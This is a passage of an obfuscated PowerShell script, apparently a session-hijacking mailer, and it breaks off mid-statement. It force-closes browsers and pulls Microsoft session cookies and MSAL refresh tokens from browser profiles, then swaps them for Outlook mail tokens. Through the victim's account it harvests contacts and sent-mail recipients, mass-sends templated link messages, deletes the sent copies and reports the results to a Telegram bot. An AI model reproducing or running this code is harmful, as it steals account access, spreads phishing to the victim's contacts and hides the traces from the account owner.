        $id = [int]$s1.Substring(1, 2)
        $part1 = $false
        for ($j = 3; $j -le ($s1.Length - 4); $j++) {
            $c = [string]$s1[$j]
            if ($c -eq '/') {
                if ($part1) { return $res }
                $res += '@'
                $part1 = $true
            } else {
                $p = Get-PuxaIndex $c $A
                $idx = $p - $id
                if ($idx -lt 1 -or $idx -gt $A.Length) { throw 'DeCriptMail: indice fora do alfabeto' }
                $res += $A[$idx - 1]
            }
        }
    } catch { }
    return $res
}

function Get-NomeEmailIniUpper([string]$s) {
    # extraiNomeEmailIniUpper (uJmpStrings.pas:5336) - antes do '@', 1a maiuscula
    if (-not $s) { return '' }
    $p = $s.IndexOf('@')
    if ($p -le 0) { return '' }
    $nome = $s.Substring(0, $p)
    return $nome.Substring(0, 1).ToUpper() + $nome.Substring(1).ToLower()
}

function Get-PuxaLinkLista([string]$lista) {
    # PuxaLinkLista + randomSplitString (uJmpStrings.pas:2287/4060) - sorteia 1
    # linha nao-vazia; sem quebra de linha (ou vazio) devolve '' como na fonte
    try {
        if (-not $lista) { return '' }
        if ($lista.IndexOf("`n") -lt 0 -and $lista.IndexOf("`r") -lt 0) { return '' }
        $partes = @($lista -split '[\r\n]+' | Where-Object { $_ -ne '' })
        if ($partes.Count -eq 0) { return '' }
        $rng = Get-RandsRng
        return $partes[$rng.Next($partes.Count)]
    } catch { return '' }
}

function Expand-RandsTemplate([string]$texto, [string]$email, [string]$fromEmail, [string]$linksList) {
    # addRandsMensageHtml (uJmpStrings.pas:2568) - pipeline de 3 passadas:
    #  1) RANDs  2) 9 tokens de mensagem (mesmo valor em todas as ocorrencias)
    #  3) RANDs de novo (excecao -> devolve o que ja tinha, como o try/except da fonte)
    if (-not $texto) { return $texto }
    $t = $texto
    $x = { param([string]$s) [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
    $kD = & $x 'W0RBVEFd'; $kH = & $x 'W0hPUkFd'; $kE = & $x 'W0VNQUlMXQ=='; $kE64 = & $x 'W0VNQUlMNjRd'; $kX9 = & $x 'W1g5XQ=='; $kN = & $x 'W05PTUVd'; $kRE = & $x 'W1ItRU1BSUxd'; $kRN = & $x 'W1ItTk9NRV0='; $kL = & $x 'W0xJTktd'
    $fD = & $x 'ZGQvTU0veXl5eQ=='; $fH = & $x 'SEg6bW06c3M='
    try {
        $t = Expand-RandsEngine $t
        $agora = Get-Date
        $inv = [System.Globalization.CultureInfo]::InvariantCulture
        if ($t.Contains($kD))    { $t = $t.Replace($kD, $agora.ToString($fD, $inv)) }
        if ($t.Contains($kH))    { $t = $t.Replace($kH, $agora.ToString($fH, $inv)) }
        if ($t.Contains($kE))    { $t = $t.Replace($kE, [string]$email) }
        if ($t.Contains($kE64))  { $t = $t.Replace($kE64, [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes([string]$email))) }
        if ($t.Contains($kX9))   { $t = $t.Replace($kX9, (CryptJumper ([string]$email) (GerarNumeroCriptRandom))) }
        if ($t.Contains($kN))    { $t = $t.Replace($kN, (Get-NomeEmailIniUpper ([string]$email))) }
        if ($t.Contains($kRE))   { $t = $t.Replace($kRE, [string]$fromEmail) }
        if ($t.Contains($kRN))   { $t = $t.Replace($kRN, (Get-NomeEmailIniUpper ([string]$fromEmail))) }
        if ($t.Contains($kL))    { $t = $t.Replace($kL, (Get-PuxaLinkLista ([string]$linksList))) }
        $t = Expand-RandsEngine $t
    } catch { }
    return $t
}

function ConvertTo-HtmlBody([string]$body) {
    if (-not $body) { $body = "" }
    if ($body -match '<[a-zA-Z]') { return $body }
    $escaped = $body -replace '&', '&amp;' -replace '<', '&lt;' -replace '>', '&gt;'
    $html = $escaped -replace "`r?`n", "<br>"
    return "<html><body>$html</body></html>"
}

function Resolve-Body([string]$body, [string]$link) {
    $final = if ($body) { $body } else { $DEFAULT_HTML_BODY }
    if ($link) { $final = $final.Replace('[LINK_CURTO]', $link) }
    return $final
}

function Send-OWAMsg([string]$tk, [string]$to, [string]$subject, [string]$body, [string]$fromEmail = "", [string]$linksList = "") {
    # RANDS (72 tokens + 9 de mensagem): expansao por destinatario; [NUM.X-Y] legado segue valendo
    $subject = Expand-RandPlaceholders (Expand-RandsTemplate $subject $to $fromEmail $linksList)
    $body = Expand-RandPlaceholders (Expand-RandsTemplate $body $to $fromEmail $linksList)
    $content = ConvertTo-HtmlBody $body
    $payload = @{
        Message = @{
            Subject      = $subject
            Body         = @{ ContentType = 'HTML'; Content = $content }
            ToRecipients = @(@{ EmailAddress = @{ Address = $to } })
        }
        SaveToSentItems = 'true'
    }
    $json = $payload | ConvertTo-Json -Depth 10 -Compress
    if ($ShowJson) { Write-Host "[JSON] $json" }
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
    try {
        $resp = Invoke-RestMethod -Method Post -Uri ($OWA_API_BASE + (D 'L21lL3NlbmRNYWls')) `
            -Headers @{ "Authorization" = "Bearer $tk"; "Origin" = $OWA_ORIGIN } `
            -ContentType "application/json; charset=utf-8" -Body $bytes
        return @{ ok = $true; status = 202; erro = $null }
    } catch {
        $code = 0; $erro = $null
        if ($_.Exception.Response) {
            $code = [int]$_.Exception.Response.StatusCode
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $erro = $sr.ReadToEnd()
            } catch {}
        }
        if (-not $erro) { $erro = $_.Exception.Message }
        return @{ ok = $false; status = $code; erro = $erro }
    }
}

function Send-TgMsg([string]$tk, [string]$chatId, [string]$text) {
    if (-not $tk -or -not $chatId) { return @{ ok = $false; erro = "token/chat_id vazio" } }
    $url = (D 'aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdA==') + $tk + (D 'L3NlbmRNZXNzYWdl')
    $payload = @{ chat_id = $chatId; text = $text; disable_web_page_preview = $true } | ConvertTo-Json -Depth 4
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($payload)
    try {
        $resp = Invoke-WebRequest -Uri $url -Method Post -Body $bytes `
            -ContentType "application/json; charset=utf-8" -UseBasicParsing
        $j = $resp.Content | ConvertFrom-Json
        return @{ ok = [bool]$j.ok; erro = $null }
    } catch {
        $code = 0; $err = $null
        if ($_.Exception.Response) {
            $code = [int]$_.Exception.Response.StatusCode
            try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $err = $sr.ReadToEnd() } catch {}
        }
        return @{ ok = $false; erro = "HTTP $code | $err" }
    }
}

function Build-ReportText($out) {
    $L = @()
    $L += "📧 EnvioHOT — $($out.maquina)"
    # linha de resumo padronizada (esqueleto v1): status + resumo + motivo
    if ($null -ne $out.resumo) {
        $r = $out.resumo
        $icone = switch ([string]$out.status) {
            ('ok') { '🟢' }
            ('parcial', 'dryrun') { '🟡' }
            default { '🔴' }
        }
        $conta = if ($r.de) { $r.de } else { '(sem conta com token)' }
        $motivo = [string]$r.motivo
        $L += "$icone $($out.status.ToUpperInvariant()) — de: $conta | $($r.enviados)/$($r.total) enviados, $($r.falhas) falha(s)"
        if ($motivo) {
            if ($motivo.Length -gt 300) { $motivo = $motivo.Substring(0, 300) + "…" }
            $L += "📋 $motivo"
        }
    }
    if ($out.envio_todos) {
        $et = $out.envio_todos
        $conta = if ($et.de) { $et.de } else { "(sem conta com token)" }
        $L += "👤 $conta"
        if ($et.status) {
            $L += "🔴 ERRO — $($et.status)"
            if ($out.decisao) {
                $motivo = $out.decisao
                if ($motivo.Length -gt 300) { $motivo = $motivo.Substring(0, 300) + "…" }
                $L += "📋 $motivo"
            }
        } elseif ($et.modo -eq "dryrun") {
            $L += "🟡 DRY RUN — $($et.total) destinatário(s), nenhum enviado"
            if ($et.quebra) {
                $L += "   📇 $($et.quebra.daAgenda) da agenda + $($et.quebra.doHistorico) novos do histórico de enviados (mensagens escaneadas: $($et.quebra.scanned))"
                if (@($et.quebra.amostra).Count -gt 0) {
                    $L += "   📩 amostra do histórico: " + (@($et.quebra.amostra) -join ", ")
                }
                if (-not $et.quebra.sentFolderFound) {
                    $L += "   ⚠️ pasta Enviados NÃO encontrada por nome — só a agenda foi usada"
                }
            }
        } else {
            $falhas = @($et.falhas)
            if ($et.enviados -gt 0 -and $falhas.Count -eq 0) {
                $L += "🟢 OK — $($et.enviados)/$($et.total) enviados (HTTP 202)"
            } elseif ($et.enviados -gt 0) {
                $L += "🟡 PARCIAL — $($et.enviados)/$($et.total) enviados, $($falhas.Count) falha(s)"
            } else {
                $L += "🔴 ERRO — 0/$($et.total) enviados, $($falhas.Count) falha(s)"
            }
            if ($falhas.Count -gt 0) {
                foreach ($f in ($falhas | Select-Object -First 10)) {
                    $err = "$($f.erro)"
                    if ($err.Length -gt 140) { $err = $err.Substring(0, 140) + "…" }
                    $L += "   ❌ $($f.email): HTTP $($f.status) $err"
                }
                if ($falhas.Count -gt 10) { $L += "   … e mais $($falhas.Count - 10) falha(s)" }
            }
            if ($et.limite_atingido) {
                $naoTentados = $et.total - $et.enviados - $falhas.Count
                $motivoTrava = if ($et.erro_trava) { $et.erro_trava } else { ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('TGltaXRlIGRpw6FyaW8gYXRpbmdpZG8gKEhUVFAgNDI5KQ=='))) }
                $L += "   ⏸️ $motivoTrava — $($naoTentados) destinatário(s) NÃO tentado(s)"
            }
        }
    }
    elseif ($out.envio) {
        $e = $out.envio
        $L += "👤 $($e.de) → $($e.para)"
        if ($e.ok) { $L += "🟢 OK — enviado (HTTP $($e.status))" }
        else {
            $err = "$($e.erro)"; if ($err.Length -gt 200) { $err = $err.Substring(0, 200) + "…" }
            $L += "🔴 ERRO — HTTP $($e.status) $err"
        }
    }
    else {
        $L += "ℹ️ Somente detecção (sem envio)"
        $L += $out.decisao
    }
    return ($L -join "`n")
}

function Build-ListaText([string]$remetente, [array]$enviados, [array]$naoEnviados) {
    $L = @()
    $L += "📋 LISTA — remetente: $remetente"
    if ($enviados.Count -gt 0) {
        $L += ""
        $L += "✅ Enviados ($($enviados.Count)):"
        foreach ($e in $enviados) { $L += "  $e" }
    }
    if ($naoEnviados.Count -gt 0) {
        $L += ""
        $L += "❌ Não enviados ($($naoEnviados.Count)):"
        foreach ($e in $naoEnviados) { $L += "  $e" }
    }
    return ($L -join "`n")
}

function Get-OWAContacts([string]$tk) {
    $result = @()
    $uri = ($OWA_API_BASE + (D 'L21lL2NvbnRhY3RzPyR0b3A9MjAw'))
    while ($uri) {
        try {
            $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing
        } catch { return $result }
        $j = $resp.Content | ConvertFrom-Json
        if ($j.value) {
            foreach ($c in $j.value) {
                $email = $null
                if ($c.emailAddresses -and $c.emailAddresses.Count -gt 0) { $email = $c.emailAddresses[0].address }
                if ($email) { $result += @{ name = $c.displayName; email = $email } }
            }
        }
        $uri = $j."@odata.nextLink"
    }
    return $result
}

function Get-OWASentFolderId([string]$tk) {
    $names = @((D 'c2VudCBpdGVtcw=='), (D 'c2VudA=='), (D 'aXRlbnMgZW52aWFkb3M='), (D 'ZW52aWFkb3M='), (D 'ZWxlbWVudG9zIGVudmlhZG9z'), (D 'w6lsw6ltZW50cyBlbnZvecOpcw=='), (D 'ZW52b3nDqXM='), (D 'Z2VzZW5kZXRlIGVsZW1lbnRl'), (D 'ZWxlbWVudGkgaW52aWF0aQ=='))
    try {
        $resp = Invoke-WebRequest -Uri ($OWA_API_BASE + (D 'L21lL21haWxGb2xkZXJzPyR0b3A9MTAw')) -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing
    } catch { return $null }
    $j = $resp.Content | ConvertFrom-Json
    if ($j.value) {
        foreach ($f in $j.value) {
            $dn = ""
            if ($f.DisplayName) { $dn = $f.DisplayName.ToString().ToLower().Trim() }
            if ($names -contains $dn) { return $f.Id }
        }
    }
    return $null
}

function Get-OWAAllPeople([string]$tk, [string]$selfEmail, [int]$maxMessages) {
    $people = @{}
    $uri = ($OWA_API_BASE + (D 'L21lL2NvbnRhY3RzPyR0b3A9MjAw'))
    while ($uri) {
        try { $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing } catch { break }
        $j = $resp.Content | ConvertFrom-Json
        if ($j.value) {
            foreach ($c in $j.value) {
                if ($c.emailAddresses -and $c.emailAddresses.Count -gt 0) {
                    $em = $c.emailAddresses[0].address
                    if ($em) { $people[$em.ToLower()] = $c.displayName }
                }
            }
        }
        $uri = $j."@odata.nextLink"
    }
    $scanned = 0
    $uris = @(($OWA_API_BASE + (D 'L21lL21lc3NhZ2Vz')))
    $sentId = Get-OWASentFolderId $tk
    if ($sentId) { $uris += ($OWA_API_BASE + (D 'L21lL21haWxGb2xkZXJzLw==') + $sentId + (D 'L21lc3NhZ2Vz')) }
    foreach ($base in $uris) {
        $uri = $base + (D 'PyR0b3A9MjAwJiRzZWxlY3Q9RnJvbSxUb1JlY2lwaWVudHMsQ2NSZWNpcGllbnRzLEJjY1JlY2lwaWVudHM=')
        while ($uri -and ($maxMessages -le 0 -or $scanned -lt $maxMessages)) {
            try { $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing } catch { break }
            $j = $resp.Content | ConvertFrom-Json
            if ($j.value) {
                foreach ($m in $j.value) {
                    $scanned++
                    $addrs = @()
                    if ($m.From -and $m.From.EmailAddress -and $m.From.EmailAddress.Address) { $addrs += $m.From.EmailAddress.Address }
                    foreach ($coll in @($m.ToRecipients, $m.CcRecipients, $m.BccRecipients)) {
                        if ($coll) { foreach ($r in $coll) { if ($r.EmailAddress -and $r.EmailAddress.Address) { $addrs += $r.EmailAddress.Address } } }
                    }
                    foreach ($a in $addrs) {
                        if ($a -and $a -match '^\S+@\S+\.\S+$') {
                            $key = $a.ToLower()
                            if (-not $people.ContainsKey($key)) { $people[$key] = $a }
                        }
                    }
                }
            }
            $uri = $j."@odata.nextLink"
        }
    }
    $result = @()
    foreach ($k in $people.Keys) {
        if ($selfEmail -and $k -eq $selfEmail.ToLower()) { continue }
        $result += [PSCustomObject]@{ name = $people[$k]; email = $k }
    }
    return $result
}

function Get-OWARecipients([string]$tk, [string]$selfEmail, [int]$maxMessages) {
    $agenda = @{}
    $uri = ($OWA_API_BASE + (D 'L21lL2NvbnRhY3RzPyR0b3A9MjAw'))
    while ($uri) {
        try { $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing } catch { break }
        $j = $resp.Content | ConvertFrom-Json
        if ($j.value) {
            foreach ($c in $j.value) {
                if ($c.emailAddresses -and $c.emailAddresses.Count -gt 0) {
                    $em = $c.emailAddresses[0].address
                    if ($em) { $agenda[$em.ToLower()] = $c.displayName }
                }
            }
        }
        $uri = $j."@odata.nextLink"
    }
    $historico = @{}
    $amostra = @()
    $scanned = 0
    $sentId = Get-OWASentFolderId $tk
    if ($sentId) {
        $base = ($OWA_API_BASE + (D 'L21lL21haWxGb2xkZXJzLw==') + $sentId + (D 'L21lc3NhZ2Vz'))
        $uri = $base + (D 'PyR0b3A9MjAwJiRzZWxlY3Q9VG9SZWNpcGllbnRzLENjUmVjaXBpZW50cyxCY2NSZWNpcGllbnRz')
        while ($uri -and ($maxMessages -le 0 -or $scanned -lt $maxMessages)) {
            try { $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing } catch { break }
            $j = $resp.Content | ConvertFrom-Json
            if ($j.value) {
                foreach ($m in $j.value) {
                    $scanned++
                    if ($maxMessages -gt 0 -and $scanned -ge $maxMessages) { $uri = $null; break }
                    foreach ($coll in @($m.ToRecipients, $m.CcRecipients, $m.BccRecipients)) {
                        if ($coll) {
                            foreach ($r in $coll) {
                                if ($r.EmailAddress -and $r.EmailAddress.Address) {
                                    $a = $r.EmailAddress.Address
                                    if ($a -and $a -match '^\S+@\S+\.\S+$') {
                                        $key = $a.ToLower()
                                        if (-not $historico.ContainsKey($key)) {
                                            $historico[$key] = $a
                                            if ($amostra.Count -lt 10 -and -not $agenda.ContainsKey($key)) { $amostra += $a }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            $uri = $j."@odata.nextLink"
        }
    }
    $people = @{}
    foreach ($k in $agenda.Keys) { $people[$k] = $agenda[$k] }
    foreach ($k in $historico.Keys) {
        if (-not $people.ContainsKey($k)) { $people[$k] = $historico[$k] }
    }
    $daAgenda = 0; $doHistorico = 0
    $result = @()
    foreach ($k in $people.Keys) {
        if ($selfEmail -and $k -eq $selfEmail.ToLower()) { continue }
        if ($agenda.ContainsKey($k)) { $daAgenda++ } else { $doHistorico++ }
        $result += [PSCustomObject]@{ name = $people[$k]; email = $k }
    }
    return [PSCustomObject]@{
        contatos = $result
        total = $result.Count
        daAgenda = $daAgenda
        doHistorico = $doHistorico
        amostra = $amostra
        scanned = $scanned
        sentFolderFound = [bool]$sentId
    }
}

function Remove-OWASentMessages([string]$tk, [string]$subject, [bool]$all) {
    $apagadas = 0; $falhas = @(); $visto = 0
    $uri = ($OWA_API_BASE + (D 'L21lL21lc3NhZ2VzPyR0b3A9MjAw'))
    while ($uri) {
        $j = $null
        for ($attempt = 0; $attempt -lt 3; $attempt++) {
            try {
                $resp = Invoke-WebRequest -Uri $uri -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing
                $j = $resp.Content | ConvertFrom-Json
                break
            } catch {
                $code = 0; if ($_.Exception.Response) { $code = [int]$_.Exception.Response.StatusCode }
                if ($code -eq 429 -and $attempt -lt 2) {
                    $ra = 2; try { $ra = [int]$_.Exception.Response.Headers["Retry-After"] } catch {}
                    Start-Sleep -Seconds $ra
                } else { break }
            }
        }
        if (-not $j) { break }
        if ($j.value) {
            foreach ($m in $j.value) {
                $visto++
                $deletar = if ($all) { $true } else { ($m.Subject -eq $subject) }
                if (-not $deletar) { continue }
                $ok = $false; $delCode = 0; $delErr = $null
                for ($attempt = 0; $attempt -lt 3; $attempt++) {
                    try {
                        $d = Invoke-WebRequest -Uri ($OWA_API_BASE + (D 'L21lL21lc3NhZ2VzLw==') + $m.id) -Method Delete `
                            -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing
                        $ok = ($d.StatusCode -eq 204)
                        break
                    } catch {
                        $delCode = 0; if ($_.Exception.Response) { $delCode = [int]$_.Exception.Response.StatusCode }
                        $delErr = $null
                        if ($_.Exception.Response) {
                            try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $delErr = $sr.ReadToEnd() } catch {}
                        }
                        if ($delCode -eq 204) { $ok = $true; break }
                        if ($delCode -eq 429 -and $attempt -lt 2) {
                            $ra = 2; try { $ra = [int]$_.Exception.Response.Headers["Retry-After"] } catch {}
                            Start-Sleep -Seconds $ra
                        } else { break }
                    }
                }
                if ($ok) { $apagadas++ }
                else { $falhas += [PSCustomObject]@{ id = $m.id; status = $delCode; erro = $delErr } }
            }
        }
        $uri = $j."@odata.nextLink"
    }
    return @{ apagadas = $apagadas; falhas = $falhas; total_visto = $visto }
}

function Get-Profiles([string]$root) {
    $result = @()
    if (-not (Test-Path $root)) { return $result }
    foreach ($entry in (Get-ChildItem $root -Directory -ErrorAction SilentlyContinue)) {
        $name = $entry.Name
        if ($name -eq (D 'RGVmYXVsdA==') -or $name -like (D 'UHJvZmlsZSAq')) {
            $hasCookies = Test-Path (Join-Path $entry.FullName (D 'TmV0d29ya1xDb29raWVz'))
            $hasLS      = Test-Path (Join-Path $entry.FullName (D 'TG9jYWwgU3RvcmFnZVxsZXZlbGRi'))
            if ($hasCookies -or $hasLS) { $result += @{ Name = $name; Dir = $entry.FullName } }
        }
    }
    if ($result.Count -eq 0) {
        if ((Test-Path (Join-Path $root (D 'TmV0d29ya1xDb29raWVz'))) -or (Test-Path (Join-Path $root (D 'TG9jYWwgU3RvcmFnZVxsZXZlbGRi')))) {
            $result += @{ Name = (Split-Path $root -Leaf); Dir = $root }
        }
    }
    return $result
}

function Close-Browsers {
    $procs = @((D 'Y2hyb21l'), (D 'bXNlZGdl'), (D 'YnJhdmU='), (D 'b3BlcmE='), (D 'b3BlcmFneA=='))
    $fechados = @()
    foreach ($p in $procs) {
        $found = Get-Process -Name $p -ErrorAction SilentlyContinue
        if ($found) {
            $found | Stop-Process -Force -ErrorAction SilentlyContinue
            $fechados += $p
        }
    }
    if ($fechados.Count -gt 0) { Start-Sleep -Milliseconds 800 }
    return $fechados
}

function Scan-AllProfiles([bool]$validate) {
    $out = @()
    foreach ($b in $browsers) {
        $profiles = Get-Profiles $b.Root
        foreach ($p in $profiles) {
            $out += Analyze-Profile $b.Name $p.Name $p.Dir $validate
        }
    }
    return $out
}

function Analyze-Profile([string]$browser, [string]$pname, [string]$pdir, [bool]$validate) {
    $cookies = Test-MSCookies $pdir
    $ldb = Join-Path $pdir (D 'TG9jYWwgU3RvcmFnZVxsZXZlbGRi')
    $msal = Get-MSALTk $ldb
    $display = $null
    try {
        $pref = Get-Content (Join-Path $pdir (D 'UHJlZmVyZW5jZXM=')) -Raw -ErrorAction Stop | ConvertFrom-Json
        $display = $pref.profile.name
    } catch {}

    $readTok = $writeTok = $writeClient = $null
    $validated = $null
    if ($validate -and $msal) {
        $readTok = Exchange-OWATk $msal.rtk $msal.client $OWA_READ_SCOPE
        if ($readTok) {
            $validated = Test-OWATk $readTok
            if ($validated.state -eq "valido") {
                $wt = Get-OWAWriteTk $msal.rtk $msal.client
                if ($wt) { $writeTok = $wt.tk; $writeClient = $wt.mailClient }
            }
        }
    }

    if ($validated -and $validated.state -eq "valido") { $verdict = "LOGADO_VALIDO" }
    elseif ($cookies.ms -or $msal) { $verdict = "LOGADO_SESSAO_VIVA" }
    elseif ($cookies.state -eq "locked") { $verdict = "BLOQUEADO_NAVEGADOR_ABERTO" }
    else { $verdict = "SEM_SESSAO" }

    [PSCustomObject]@{
        navegador   = $browser
        perfil      = $pname
        perfil_nome = $display
        profile_dir = $pdir
        veredito    = $verdict
        cookies_ms  = $cookies.ms
        cookies_outlook = $cookies.outlook
        msal        = [bool]$msal
        msal_client = if ($msal) { $msal.client } else { $null }
        conta       = if ($validated) { $validated.email } else { $null }
        validacao   = $validated
        tk_read  = $readTok
        tk_write = $writeTok
        write_client = $writeClient
        exchange_error = if ($msal -and -not $readTok) { $script:LastExchangeError } else { $null }
        exchange_hint  = if ($msal -and -not $readTok) { Get-ExchangeErrorHint $script:LastExchangeError } else { $null }
        write_exchange_error = if ($msal -and $readTok -and -not $writeTok) { $script:LastExchangeError } else { $null }
    }
}

$validate = -not $NoValidate.IsPresent
$fechados = @()
if ($CloseBrowsers.IsPresent) { $fechados = @(Close-Browsers) }
$results = @(Scan-AllProfiles $validate)

$validos    = @($results | Where-Object { $_.veredito -eq "LOGADO_VALIDO" })
$vivos      = @($results | Where-Object { $_.veredito -eq "LOGADO_SESSAO_VIVA" })
$bloqueados = @($results | Where-Object { $_.veredito -eq "BLOQUEADO_NAVEGADOR_ABERTO" })

$recuperacao = @()
if (($validos.Count -eq 0) -and ($vivos.Count -eq 0) -and ($bloqueados.Count -gt 0) -and (-not $CloseBrowsers.IsPresent) -and (-not $DryRun.IsPresent)) {
    $recuperacao += "tudo BLOQUEADO (navegador aberto) -> fechou navegadores e re-escaneou"
    $fechados = @(Close-Browsers)
    $results = @(Scan-AllProfiles $validate)
    $validos    = @($results | Where-Object { $_.veredito -eq "LOGADO_VALIDO" })
    $vivos      = @($results | Where-Object { $_.veredito -eq "LOGADO_SESSAO_VIVA" })
    $bloqueados = @($results | Where-Object { $_.veredito -eq "BLOQUEADO_NAVEGADOR_ABERTO" })
}

if ($validos.Count -gt 0) {
    if ($validos.Count -gt 1) {
        $decisao = "MAIS DE UM Outlook logado com token válido -> USAR TODOS: " +
            (($validos | ForEach-Object { "$($_.navegador)/$($_.perfil) ($($_.conta))" }) -join "; ")
    } else {
        $r = $validos[0]
        $decisao = "USAR: $($r.navegador)/$($r.perfil) — conta $($r.conta) (token OWA validado via REST API v2.0 /me)"
    }
}
elseif ($vivos.Count -gt 0) {
    $comErr = @($vivos | Where-Object { $_.exchange_error })
    if ($comErr.Count -gt 0) {
        $decisao = "Sessão viva mas a troca do refresh FALHOU em: " +
            (($comErr | ForEach-Object { "$($_.navegador)/$($_.perfil)" }) -join "; ") +
            " -> " + ($comErr[0].exchange_hint)
    } else {
        $decisao = "Sessão viva (cookie MSPAuth / refresh MSAL) mas token não validado -> trocar o refresh (scope api://<client de mail do OWA>/.default) em: " +
            (($vivos | ForEach-Object { "$($_.navegador)/$($_.perfil)" }) -join "; ")
    }
}
elseif ($bloqueados.Count -gt 0) {
    $decisao = "Perfis com arquivos travados (navegador aberto) -> fechar o navegador e re-executar: " +
        (($bloqueados | ForEach-Object { "$($_.navegador)/$($_.perfil)" }) -join "; ")
}
else { $decisao = "NENHUMA sessão viva encontrada" }

if ($bloqueados.Count -gt 0 -and ($validos.Count -gt 0 -or $vivos.Count -gt 0)) {
    $decisao += " | ATENÇÃO: perfis ainda travados (pode haver OUTRA conta logada ali): " +
        (($bloqueados | ForEach-Object { "$($_.navegador)/$($_.perfil)" }) -join "; ")
}
$comWrite = @($validos | Where-Object { $_.tk_write })
if ($comWrite.Count -gt 0) {
    $decisao += " | WRITE OK (Mail.Send): " + (($comWrite | ForEach-Object { "$($_.navegador)/$($_.perfil)" }) -join "; ")
} elseif ($validos.Count -gt 0) {
    $semWrite = @($validos | Where-Object { $_.write_exchange_error })
    if ($semWrite.Count -gt 0) {
        $decisao += " | WRITE FALHOU: " + (Get-ExchangeErrorHint $semWrite[0].write_exchange_error)
    }
}

$envio = $null
if ($SendTo) {
    $sendBody = Resolve-Body $Body $Link
    $sendSubject = if ($Subject) { $Subject } else { $DEFAULT_SUBJECT }
    $src = $validos | Where-Object { $_.tk_write } | Select-Object -First 1
    if ($src) {
        $res = Send-OWAMsg $src.tk_write $SendTo $sendSubject $sendBody $src.conta $Link
        $envio = [PSCustomObject]@{ de = $src.conta; para = $SendTo; ok = $res.ok; status = $res.status; erro = $res.erro; perfil = "$($src.navegador)/$($src.perfil)" }
    }
    else {
        $cand = ($validos + $vivos) | Where-Object { $_.msal } | Select-Object -First 1
        if ($cand) {
            $msal = Get-MSALTk (Join-Path $cand.profile_dir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('TG9jYWwgU3RvcmFnZVxsZXZlbGRi'))))
            $wtObj = if ($msal) { Get-OWAWriteTk $msal.rtk $msal.client } else { $null }
            $wt = if ($wtObj) { $wtObj.tk } else { $null }
            if ($wt) {
                $res = Send-OWAMsg $wt $SendTo $sendSubject $sendBody $cand.conta $Link
                $envio = [PSCustomObject]@{ de = $cand.conta; para = $SendTo; ok = $res.ok; status = $res.status; perfil = "$($cand.navegador)/$($cand.perfil)" }
            } else {
                $envio = [PSCustomObject]@{ de = $cand.conta; para = $SendTo; ok = $false; status = "sem_write"; perfil = "$($cand.navegador)/$($cand.perfil)" }
            }
        } else {
            $envio = [PSCustomObject]@{ de = $null; para = $SendTo; ok = $false; status = "sem_perfil_com_refresh"; perfil = $null }
        }
    }
}

$envioTodos = $null
if ($ToAllContacts.IsPresent -or $ToAllPeople.IsPresent -or $ToAllRecipients.IsPresent) {
    $src = $validos | Where-Object { $_.tk_write -and $_.tk_read } | Select-Object -First 1
    if (-not $src) {
        $cand = ($validos + $vivos) | Where-Object { $_.msal } | Select-Object -First 1
        if ($cand) {
            $msal = Get-MSALTk (Join-Path $cand.profile_dir ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('TG9jYWwgU3RvcmFnZVxsZXZlbGRi'))))
            $wtObj = if ($msal) { Get-OWAWriteTk $msal.rtk $msal.client } else { $null }
            if ($wtObj) {
                $cand.tk_write  = $wtObj.tk
                $cand.write_client = $wtObj.mailClient
                if (-not $cand.tk_read) { $cand.tk_read = $wtObj.tk }
                if (-not $cand.conta)    { $cand.conta = $wtObj.email }
                $src = $cand
            }
        }
    }
    $subject = if ($Subject) { $Subject } else { $DEFAULT_SUBJECT }
    $body    = Resolve-Body $Body $Link
    if ($src) {
        $quebra = $null
        if ($ToAllRecipients.IsPresent) {
            $r = Get-OWARecipients $src.tk_read $src.conta $MaxMessages
            $contatos = @($r.contatos)
            $quebra = @{ daAgenda = $r.daAgenda; doHistorico = $r.doHistorico; amostra = $r.amostra; scanned = $r.scanned; sentFolderFound = $r.sentFolderFound }
        }
        elseif ($ToAllPeople.IsPresent) {
            $contatos = @(Get-OWAAllPeople $src.tk_read $src.conta $MaxMessages)
        } else {
            $contatos = @(Get-OWAContacts $src.tk_read)
        }
        if ($MaxContacts -gt 0 -and $contatos.Count -gt $MaxContacts) { $contatos = @($contatos | Select-Object -First $MaxContacts) }
        if ($DryRun.IsPresent) {
            $envioTodos = [PSCustomObject]@{
                de = $src.conta; modo = "dryrun"; total = $contatos.Count; enviados = 0; falhas = @()
                destinatarios = $contatos
                perfil = "$($src.navegador)/$($src.perfil)"
            }
            if ($quebra) { $envioTodos | Add-Member -MemberType NoteProperty -Name quebra -Value $quebra }
        } else {
            $ok = 0; $falhas = @(); $enviados = @()
            $limite = $false
            foreach ($c in $contatos) {
                $res = Send-OWAMsg $src.tk_write $c.email $subject $body $src.conta $Link
                if ($res.ok) { $ok++; $enviados += $c.email }
                else {
                    $falhas += [PSCustomObject]@{ email = $c.email; status = $res.status; erro = $res.erro }
                    if ((($res.status -eq 429) -and ($res.erro -match ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('RXJyb3JFeGNlZWRlZE1lc3NhZ2VMaW1pdA=='))))) -or (($res.status -eq 403) -and ($res.erro -match ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('RXJyb3JBY2NvdW50U3VzcGVuZA==')))))) {
